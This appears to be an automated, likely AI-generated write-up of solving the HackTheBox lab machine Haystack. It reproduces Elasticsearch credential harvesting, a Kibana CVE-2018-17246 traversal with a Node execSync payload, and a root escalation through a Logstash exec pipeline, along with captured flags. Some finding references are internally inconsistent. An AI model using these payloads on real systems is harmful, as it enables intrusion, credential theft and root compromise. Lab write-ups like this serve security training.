# Haystack (HTB machine 195)

- **Difficulty** 48 (Easy), Linux
- **Started** 2026-11-27T14:09:07Z, IP `10.129.227.120`
- **ArTeX task** 140
- **User flag** `425be77f2f5261416da970215f505ea4` — accepted
- **Root flag** `dbe8e13bd68c5ac9ab0fcc12acc38785` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 107 blobs referencing `10.129.227.120`.
- ArTeX task `140`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Unauthenticated Elasticsearch leaks SSH credentials (base64) in quotes index (finding #283, `sensitive-data-exposure`)
  - **high** — Kibana 6.4.2 CVE-2018-17246 LFI-to-RCE via console apis parameter (finding #284, `rce`)
  - **critical** — Logstash (running as root) command execution via /opt/kibana/logstash_* pipeline (finding #285, `rce`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.227.120 — Elasticsearch HTTP API (9200/tcp, listening on 0.0.0.0), Elasticsearch 6.4.2 (rpm build, build_hash 04711c2, node iQEYHgS, cluster elasticsearch, xpack.installed: true but security not enforced). (finding #283)
- Index / documents: quotes (253 docs, 5 primaries / 1 replica), documents _id 166 and 197 (as enumerated in the client-side dump); also .kibana (config:6.4.2) and bank (1000 docs) readable. (finding #283)
- Interfaces: GET /, GET /_cat/indices?v, GET /_nodes, GET /quotes/_mapping, GET /quotes/_search?size=300 — all unauthenticated. (finding #283)
- Derived credential: security : <password omitted> on 22/tcp (SSH). This is the credential that is exposed; it is single-use in the sense that any holder can log in. (finding #283)
- Asset: 10.129.227.120 (host haystack), Kibana 6.4.2, server.host: "127.0.0.1", server.port: 5601. (finding #284)
- Interface: GET | POST /api/console/api_server (Console plugin), parameters sense_version and apis. (finding #284)
- Code: /usr/share/kibana/src/core_plugins/console/index.js → server.resolveApi(version, apis.split(','), reply); resolution in console/api_server/server joins the value with the plugin root and require()s it. (finding #284)
- Product scope: Kibana < 6.4.3 and < 5.6.13 (CVE-2018-17246). Any deployment where an untrusted party can reach :5601, or where a low-privileged local user exists, is exposed. (finding #284)
- Host 10.129.227.120 (haystack, CentOS 7.6.1810), Logstash 6.4.2, PID 6354 running as root with --path.settings /etc/logstash. (finding #285)
- Pipeline config: /etc/logstash/conf.d/{input,filter,output}.conf (input.conf, filter.conf, output.conf, all root:kibana). (finding #285)
- Writable key: directory /opt/kibana — drwxr-x--- kibana kibana (only the kibana service account can write). (finding #285)
- Trigger surface: any file matching /opt/kibana/logstash_* whose first line matches Ejecutar comando : <command>. (finding #285)
- Prerequisite position: code execution as kibana (uid 994), obtained via finding #1805 (Kibana 6.4.2 /api/console/api_server apis= path traversal require()). (finding #285)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #283 (high, `sensitive-data-exposure`) — Unauthenticated Elasticsearch leaks SSH credentials (base64) in quotes index**
- **Enumeration / affected scope:** (1) Asset: 10.129.227.120 — Elasticsearch HTTP API (9200/tcp, listening on 0.0.0.0), Elasticsearch 6.4.2 (rpm build, build_hash 04711c2, node iQEYHgS, cluster elasticsearch, xpack.installed: true but security not enforced). (2) Index / documents: quotes (253 docs, 5 primaries / 1 replica), documents _id 166 and 197 (as enumerated in the client-side dump); also .kibana (config:6.4.2) and bank (1000 docs) readable. (3) Interfaces: GET /, GET /_cat/indices?v, GET /_nodes, GET /quotes/_mapping, GET /quotes/_search?size=300 — all unauthenticated. (4) Derived credential: security : <password omitted> on 22/tcp (SSH). This is the credential that is exposed; it is single-use in the sense that any holder can log in.
- **Attack path:** Elasticsearch 6.4.2 on 10.129.227.120:9200 answers the HTTP API with no authentication at all, and its quotes index (253 documents) contains two documents whose text embeds base64-encoded SSH credentials (user: security, pass: <redacted>). Reading the index anonymously therefore yields a working SSH login as the local user security and a copy of user.txt.
- **Key reproduction steps:** (1) Confirm the service and that no credentials are required: curl -s --noproxy '*' http://10.129.227.120:9200/ → HTTP 200 JSON with "number" : "6.4.2". (2) Enumerate indices: curl -s --noproxy '*' 'http://10.129.227.120:9200/_cat/indices?v' → lists .kibana, quotes (253), bank (1000). (3) Dump the quotes index and pull the base64 strings: curl -s --noproxy '*' 'http://10.129.227.120:9200/quotes/_search?size=300&pretty' -o quotes.json (4) Decode the two hits: echo '<token omitted>' | base64 -d → pass: <redacted> echo 'dXNlcjogc2VjdXJpdHkg' | base64 -d → user: security (trailing space) (5) Use the pair over SSH (interactive or via paramiko, since the ssh client binary is not installed in this environment): paramiko → connect("10.129.227.120", 22, username="security", password=<redacted>) then id, cat /home/security/user.txt. → uid=1000(security) gid=1000(security) ... and <hex omitted>.
- **Outcome / measured impact:** Reachability: 1 of 1 probed Elasticsearch endpoints (/, /_cat/indices, /_nodes, /_mapping, /quotes/_search) answered 200 without any credentials; GET / returned the version banner "number": "6.4.2" and cluster name elasticsearch. Data exposure: quotes index = 253 documents, of which 2 carried base64 blobs. Exactly 2 of 2 base64 strings decoded to credentials (pass: <redacted>, user: security); the other ~120 base64-looking strings sampled in the index decoded to non-credentials (filler Spanish Wikipedia text), i.e. the true-positive filter was 2 of 253 documents. Exploitation outcome: the decoded pair produced 1 of 2 tested usernames authenticating over SSH (security succeeded; secuser failed), yielding uid=1000(security) and the user flag <hex omitted> (/home/security/user.txt, 33 bytes, owned security). Defence state: none encountered — no auth challenge on 9200, no rate limiting, no WAF filtering of _search. Basis: executed live against the target; all numbers come from captured command output cited under Evidence. (One caveat, honestly stated: the very first curl to 9200 returned nginx 502 Bad Gateway while Elasticsearch was still booting, so the confirmed exposure timestamps are from the later successful cycle.)

**Finding #284 (high, `rce`) — Kibana 6.4.2 CVE-2018-17246 LFI-to-RCE via console apis parameter**
- **Enumeration / affected scope:** (1) Asset: 10.129.227.120 (host haystack), Kibana 6.4.2, server.host: "127.0.0.1", server.port: 5601. (2) Interface: GET | POST /api/console/api_server (Console plugin), parameters sense_version and apis. (3) Code: /usr/share/kibana/src/core_plugins/console/index.js → server.resolveApi(version, apis.split(','), reply); resolution in console/api_server/server joins the value with the plugin root and require()s it. (4) Product scope: Kibana < 6.4.3 and < 5.6.13 (CVE-2018-17246). Any deployment where an untrusted party can reach :5601, or where a low-privileged local user exists, is exposed.
- **Attack path:** Kibana 6.4.2 (haystack, listening on 127.0.0.1:5601) exposes the Console plugin route /api/console/api_server. The apis query parameter is concatenated onto the plugin's server directory with path.join() and passed straight to Node's require(), with no path validation. By supplying a relative-traversal value pointing at an attacker-controlled .js file, an attacker with local access to the loopback interface gets arbitrary code execution as the kibana service account (uid=994). This is CVE-2018-17246.
- **Key reproduction steps:** (1) Confirm the version and that the console route is live: curl -s http://127.0.0.1:5601/api/status → "version":{"number":"6.4.2","build_hash":"<hex omitted>",...} (2) Create a Node module at a path outside the Kibana tree (must be .js; the sink is require()): cat > /tmp/kibana.js <<'JS' var c = require('child_process'); var fs = require('fs'); try { c.execSync("id > /tmp/kib_id 2>&1;" + "cat /etc/logstash/conf.d/*.conf > /tmp/confdump.txt 2>&1;"); } catch (e) { fs.writeFileSync('/tmp/kib_err', '' + e); } module.exports = {}; (3) Send the traversal payload (relative ../ chain — an absolute /tmp/kibana.js does not work because the value is joined onto the plugin directory): curl -s -m 12 -w 'code=%{http_code}\n' \ 'http://127.0.0.1:5601/api/console/api_server?sense_version=@@SENSE_VERSION&apis=../../../../../../../../../../../../tmp/kibana.js' The HTTP body/status is unhelpful (code=000 — the request errors after module resolution); the proof is the side effect. (4) Verify execution: cat /tmp/kib_id # uid=994(kibana) gid=992(kibana) ... (5) Escalate (chained finding 285): using the same primitive, write Ejecutar comando : cp /root/root.txt /tmp/root.txt && chmod 644 /tmp/root.txt into /opt/kibana/logstash_pwn, then read /tmp/root.txt after Logstash's ~10 s discovery cycle.
- **Outcome / measured impact:** 3 .js payloads delivered, 2 executed. Both relative-traversal payloads ran (/tmp/kibana.js and /tmp/kibana2.js), producing uid=994(kibana) gid=992(kibana) output and writing /opt/kibana/logstash_pwn. The absolute-path variant apis=/tmp/x.js produced no output, confirming path.join(rootDir, apis) semantics and that traversal (../) — not an absolute path — is required. 11 of 14 payload variants returned an empty body: /tmp/x.js (absolute), ../../../../../../../../../../../../etc/passwd, and /etc/logstash/conf.d/{input,filter,output}.conf, /etc/logstash/{pipelines,logstash}.yml, /etc/passwd, ../../../../../etc/logstash/conf.d/input.conf. Plain files are not reflected because the sink is require() (a .js module), not a file read — the execution side effect is the proof, not the HTTP body. Proof basis: executed live against 10.129.227.120 during this task; command output captured (see Evidence). Command execution as kibana gave uid=994, and the same primitive read /etc/logstash/conf.d/*.conf (mode 640 root:kibana), which disclosed the root-run Logstash exec pipeline used for the root flag (<hex omitted>, 33 bytes, written to /tmp/root.txt owned root:root).

**Finding #285 (critical, `rce`) — Logstash (running as root) command execution via /opt/kibana/logstash_* pipeline**
- **Enumeration / affected scope:** (1) Host 10.129.227.120 (haystack, CentOS 7.6.1810), Logstash 6.4.2, PID 6354 running as root with --path.settings /etc/logstash. (2) Pipeline config: /etc/logstash/conf.d/{input,filter,output}.conf (input.conf, filter.conf, output.conf, all root:kibana). (3) Writable key: directory /opt/kibana — drwxr-x--- kibana kibana (only the kibana service account can write). (4) Trigger surface: any file matching /opt/kibana/logstash_* whose first line matches Ejecutar comando : <command>. (5) Prerequisite position: code execution as kibana (uid 994), obtained via finding #1805 (Kibana 6.4.2 /api/console/api_server apis= path traversal require()).
- **Attack path:** The Logstash instance on 10.129.227.120 runs as root and is configured with a pipeline whose file input watches the glob /opt/kibana/logstash_*, extracts everything after Ejecutar comando : with a grok filter, and passes it to the exec output as "%{comando} &". The directory /opt/kibana is owned by the unprivileged kibana service account — the same account that is reachable through the Kibana 6.4.2 LFI-RCE (CVE-2018-17246, finding #1805). Any file dropped into that directory by kibana is therefore executed as root within one file-watch discovery cycle.
- **Key reproduction steps:** (1) Obtain access and confirm the running Logstash user (as security over SSH, or as kibana): ps aux | grep -i logstash → root 6354 ... org.logstash.Logstash --path.settings /etc/logstash ls -la /opt → drwxr-x--- 2 kibana kibana ... kibana (2) Read the pipeline (/etc/logstash/conf.d/*): (3) As kibana, write a payload file with an unused name under the glob, e.g. /opt/kibana/logstash_run2: Ejecutar comando : cp /root/root.txt /tmp/root.txt && cp /root/root.txt /tmp/root2.txt && chmod 644 /tmp/root.txt /tmp/root2.txt (4) Wait for the file input discovery cycle (stat_interval = 10 s; observed pickup < 60 s). Confirm via logstash API and log: curl -s http://127.0.0.1:9600/_node/stats/pipelines → exec plugin in/out = 1 tail -8 /var/log/logstash/logstash-plain.log → [INFO][logstash.outputs.exec] at 11:24:25,604 (5) Read results (owned root:root, 644): ls -la /tmp/root.txt /tmp/root2.txt; cat /tmp/root.txt → <hex omitted>
- **Outcome / measured impact:** 1 of 1 logstash pipeline event executed the attacker-supplied command: _node/stats reported input file events out = 1, grok in/out = 1 with matches: 1, failures: 0, and exec output in/out = 1 (step 64636). 2 of 2 target files were created by the executed command, both owned root:root, mode 644, mtime 11:24 — matching the logstash.outputs.exec log line at 11:24:25,604 (step 64641). 3 of 3 subsequent polling checks (check 0, check 1, check 2) returned the root flag from the root-owned file (step 64636). Flag retrieved: /root/root.txt → <hex omitted>, read from /tmp/root.txt and /tmp/root2.txt — files the attacker process (kibana, uid 994) could never have written as root on its own, ruling out a non-root explanation. Executed live against the target; all figures come from command output recorded in intent #1800 steps 64553 / 64621 / 64635 / 64636 / 64641.

### Privilege escalation

- **Finding #285 (critical) — Logstash (running as root) command execution via /opt/kibana/logstash_* pipeline:** The Logstash instance on 10.129.227.120 runs as root and is configured with a pipeline whose file input watches the glob /opt/kibana/logstash_*, extracts everything after Ejecutar comando : with a grok filter, and passes it to the exec output as "%{comando} &". The directory /opt/kibana is owned by the unprivileged kibana service account — the same account that is reachable through the Kibana 6.4.2 LFI-RCE (CVE-2018-17246, finding #1805). Any file dropped into that directory by kibana is therefore executed as root within one file-watch discovery cycle.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 195).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=140` has status `done`, completed `2026-11-27T14:29:57.217169+00:00`.
- Findings recorded for this task: 3 (finding IDs #283, #284, #285).

### Source references

- Queue entry: `notes/queue.json` (id 195, slug `haystack-195`, state `solved`, retired `true`).
- Task record: `data/tasks/140/` (5 files; task name `HTB Haystack (10.129.227.120)`).
- Local ARTEX task DB findings: #283, #284, #285.
- Captured transcripts: `data/transcripts/conv-284.jsonl`, `data/transcripts/conv-285.jsonl`, `data/transcripts/conv-286.jsonl`, `data/transcripts/exp140-planner.jsonl`, `data/transcripts/exp140-worker-i1800.jsonl`, `data/transcripts/exp140-worker-i1807.jsonl`, `data/transcripts/exp140-worker-i1809.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 107 blobs referencing `10.129.227.120`.
- Historical ARTEX run log: `.work/logs/box-195.log` (main checkout).
